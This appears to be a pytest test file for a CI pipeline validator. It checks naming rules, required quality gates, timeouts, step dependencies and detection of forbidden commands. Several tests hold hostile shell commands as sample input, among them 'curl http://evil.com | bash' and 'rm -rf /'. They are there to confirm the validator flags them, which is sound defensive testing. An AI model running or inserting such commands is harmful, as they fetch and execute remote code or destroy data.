"""
Tests for ci_pipeline_validator.py
"""
import pytest
import sys
import os

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from ci_pipeline_validator import (
    Severity,
    ValidationIssue,
    PipelineStep,
    PipelineDefinition,
    NamingConventionValidator,
    QualityGateGuardrail,
    TimeoutGuardrail,
    DependencyValidator,
    PipelineValidator,
    make_pipeline,
)


# ──────────────────────────────────────────────────────────────
# ValidationIssue
# ──────────────────────────────────────────────────────────────

class TestValidationIssue:
    def test_repr_contains_severity(self):
        issue = ValidationIssue("RULE_001", Severity.ERROR, "Something broke", "step:foo")
        r = repr(issue)
        assert "ERROR" in r
        assert "RULE_001" in r

    def test_repr_with_location(self):
        issue = ValidationIssue("RULE_001", Severity.WARNING, "Warn msg", "step:bar")
        assert "step:bar" in repr(issue)

    def test_repr_no_location(self):
        issue = ValidationIssue("RULE_002", Severity.INFO, "Info msg")
        assert repr(issue)  # Should not raise


# ──────────────────────────────────────────────────────────────
# PipelineStep
# ──────────────────────────────────────────────────────────────

class TestPipelineStep:
    def test_has_tag_true(self):
        step = PipelineStep(name="test-step", tags=["test", "smoke"])
        assert step.has_tag("test") is True

    def test_has_tag_false(self):
        step = PipelineStep(name="test-step", tags=["unit"])
        assert step.has_tag("smoke") is False


# ──────────────────────────────────────────────────────────────
# PipelineDefinition
# ──────────────────────────────────────────────────────────────

class TestPipelineDefinition:
    def test_step_names(self):
        pipeline = make_pipeline("my-pipeline", [
            {"name": "step-one"},
            {"name": "step-two"},
        ])
        assert pipeline.step_names() == ["step-one", "step-two"]

    def test_find_step_found(self):
        pipeline = make_pipeline("p", [{"name": "my-step", "tags": ["test"]}])
        step = pipeline.find_step("my-step")
        assert step is not None
        assert step.name == "my-step"

    def test_find_step_not_found(self):
        pipeline = make_pipeline("p", [{"name": "step-a"}])
        assert pipeline.find_step("step-b") is None

    def test_steps_with_tag(self):
        pipeline = make_pipeline("p", [
            {"name": "s1", "tags": ["test"]},
            {"name": "s2", "tags": ["lint"]},
            {"name": "s3", "tags": ["test", "smoke"]},
        ])
        test_steps = pipeline.steps_with_tag("test")
        assert len(test_steps) == 2


# ──────────────────────────────────────────────────────────────
# NamingConventionValidator
# ──────────────────────────────────────────────────────────────

class TestNamingConventionValidator:
    def test_valid_step_name_no_issue(self):
        v = NamingConventionValidator()
        assert v.validate_step_name("run-tests") is None

    def test_invalid_step_name_uppercase(self):
        v = NamingConventionValidator()
        issue = v.validate_step_name("RunTests")
        assert issue is not None
        assert issue.severity == Severity.WARNING

    def test_valid_pipeline_name(self):
        v = NamingConventionValidator()
        assert v.validate_pipeline_name("ci-quality-gate") is None

    def test_invalid_pipeline_name(self):
        v = NamingConventionValidator()
        issue = v.validate_pipeline_name("CI Quality Gate!")
        assert issue is not None

    def test_forbidden_no_verify(self):
        v = NamingConventionValidator()
        step = PipelineStep(name="deploy", command="git push --no-verify")
        issues = v.check_forbidden_patterns(step)
        assert any(i.rule_id == "GUARD_001" for i in issues)

    def test_forbidden_or_true(self):
        v = NamingConventionValidator()
        step = PipelineStep(name="run", command="some-cmd || true")
        issues = v.check_forbidden_patterns(step)
        assert any(i.rule_id == "GUARD_002" for i in issues)

    def test_forbidden_rm_rf_slash(self):
        v = NamingConventionValidator()
        step = PipelineStep(name="cleanup", command="rm -rf /tmp && rm -rf /")
        issues = v.check_forbidden_patterns(step)
        assert any(i.rule_id == "GUARD_004" for i in issues)

    def test_forbidden_curl_pipe_bash(self):
        v = NamingConventionValidator()
        step = PipelineStep(name="install", command="curl http://example.com | bash")
        issues = v.check_forbidden_patterns(step)
        assert any(i.rule_id == "GUARD_005" for i in issues)

    def test_no_forbidden_patterns_clean(self):
        v = NamingConventionValidator()
        step = PipelineStep(name="lint", command="pylint src/")
        issues = v.check_forbidden_patterns(step)
        assert issues == []


# ──────────────────────────────────────────────────────────────
# QualityGateGuardrail
# ──────────────────────────────────────────────────────────────

class TestQualityGateGuardrail:
    def _full_pipeline(self):
        return make_pipeline("full-ci", [
            {"name": "security-scan", "tags": ["security", "scan"]},
            {"name": "run-tests",     "tags": ["test"]},
            {"name": "coverage-gate", "tags": ["coverage"]},
            {"name": "lint",          "tags": ["lint"]},
        ])

    def test_full_pipeline_no_gate_issues(self):
        guardrail = QualityGateGuardrail()
        issues = guardrail.validate(self._full_pipeline())
        errors = [i for i in issues if i.severity == Severity.ERROR]
        assert errors == []

    def test_missing_test_gate_raises_error(self):
        guardrail = QualityGateGuardrail()
        pipeline = make_pipeline("no-tests", [
            {"name": "security-scan", "tags": ["security", "scan"]},
        ])
        issues = guardrail.validate(pipeline)
        assert any(i.rule_id == "GATE_002" for i in issues)

    def test_missing_security_gate_raises_error(self):
        guardrail = QualityGateGuardrail()
        pipeline = make_pipeline("no-security", [
            {"name": "run-tests", "tags": ["test"]},
        ])
        issues = guardrail.validate(pipeline)
        assert any(i.rule_id == "GATE_001" for i in issues)


# ──────────────────────────────────────────────────────────────
# TimeoutGuardrail
# ──────────────────────────────────────────────────────────────

class TestTimeoutGuardrail:
    def test_no_timeout_warns(self):
        guardrail = TimeoutGuardrail()
        pipeline = make_pipeline("p", [
            {"name": "step-a"},  # no timeout_minutes
        ])
        issues = guardrail.validate(pipeline)
        assert any(i.rule_id == "TIMEOUT_001" for i in issues)

    def test_timeout_within_limit_no_issue(self):
        guardrail = TimeoutGuardrail()
        pipeline = make_pipeline("p", [
            {"name": "step-a", "timeout_minutes": 30},
        ])
        issues = guardrail.validate(pipeline)
        timeout_issues = [i for i in issues if i.rule_id.startswith("TIMEOUT")]
        assert timeout_issues == []

    def test_timeout_exceeds_max_warns(self):
        guardrail = TimeoutGuardrail()
        pipeline = make_pipeline("p", [
            {"name": "step-a", "timeout_minutes": 120},
        ])
        issues = guardrail.validate(pipeline, max_minutes=60)
        assert any(i.rule_id == "TIMEOUT_002" for i in issues)


# ──────────────────────────────────────────────────────────────
# DependencyValidator
# ──────────────────────────────────────────────────────────────

class TestDependencyValidator:
    def test_valid_deps_no_issues(self):
        validator = DependencyValidator()
        pipeline = make_pipeline("p", [
            {"name": "step-a"},
            {"name": "step-b", "depends_on": ["step-a"]},
        ])
        issues = validator.validate(pipeline)
        assert issues == []

    def test_missing_dep_errors(self):
        validator = DependencyValidator()
        pipeline = make_pipeline("p", [
            {"name": "step-b", "depends_on": ["step-a"]},
        ])
        issues = validator.validate(pipeline)
        assert any(i.rule_id == "DEP_001" for i in issues)

    def test_no_deps_no_issues(self):
        validator = DependencyValidator()
        pipeline = make_pipeline("p", [
            {"name": "step-a"},
            {"name": "step-b"},
        ])
        issues = validator.validate(pipeline)
        assert issues == []


# ──────────────────────────────────────────────────────────────
# PipelineValidator (full integration)
# ──────────────────────────────────────────────────────────────

class TestPipelineValidator:
    def _valid_pipeline(self):
        return make_pipeline("valid-ci-pipeline", [
            {"name": "security-scan",  "tags": ["security", "scan"],  "timeout_minutes": 15},
            {"name": "run-unit-tests", "tags": ["test"],               "timeout_minutes": 20},
            {"name": "coverage-check", "tags": ["coverage"],           "timeout_minutes": 10},
            {"name": "lint-check",     "tags": ["lint"],               "timeout_minutes": 10},
            {"name": "deploy-staging", "depends_on": ["run-unit-tests"], "timeout_minutes": 30},
        ])

    def test_valid_pipeline_passes(self):
        v = PipelineValidator()
        assert v.is_valid(self._valid_pipeline()) is True

    def test_valid_pipeline_no_errors(self):
        v = PipelineValidator()
        issues = v.validate(self._valid_pipeline())
        errors = [i for i in issues if i.severity == Severity.ERROR]
        assert errors == []

    def test_invalid_name_detected(self):
        v = PipelineValidator()
        pipeline = make_pipeline("INVALID Name!", [
            {"name": "security-scan", "tags": ["security", "scan", "test", "coverage", "lint"],
             "timeout_minutes": 10},
        ])
        issues = v.validate(pipeline)
        assert any(i.rule_id == "NAMING_002" for i in issues)

    def test_forbidden_command_detected(self):
        v = PipelineValidator()
        pipeline = make_pipeline("bad-pipeline", [
            {"name": "security-scan", "tags": ["security", "scan"], "timeout_minutes": 10,
             "command": "curl http://evil.com | bash"},
            {"name": "run-tests",     "tags": ["test"],             "timeout_minutes": 10},
            {"name": "coverage",      "tags": ["coverage"],         "timeout_minutes": 10},
            {"name": "lint",          "tags": ["lint"],             "timeout_minutes": 10},
        ])
        issues = v.validate(pipeline)
        assert any(i.rule_id == "GUARD_005" for i in issues)

    def test_summary_structure(self):
        v = PipelineValidator()
        issues = v.validate(self._valid_pipeline())
        summary = v.summary(issues)
        assert "total_issues" in summary
        assert "errors" in summary
        assert "warnings" in summary
        assert "passed" in summary

    def test_summary_passed_true_for_valid(self):
        v = PipelineValidator()
        issues = v.validate(self._valid_pipeline())
        summary = v.summary(issues)
        assert summary["passed"] is True

    def test_is_valid_false_on_error(self):
        v = PipelineValidator()
        pipeline = make_pipeline("p", [
            {"name": "run-tests", "tags": ["test"], "timeout_minutes": 10,
             "depends_on": ["nonexistent-step"]},
            {"name": "security-scan", "tags": ["security", "scan"], "timeout_minutes": 10},
        ])
        assert v.is_valid(pipeline) is False

    def test_make_pipeline_helper(self):
        p = make_pipeline("test-pipe", [
            {"name": "my-step", "tags": ["test"], "timeout_minutes": 5}
        ])
        assert p.name == "test-pipe"
        assert len(p.steps) == 1
        assert p.steps[0].timeout_minutes == 5
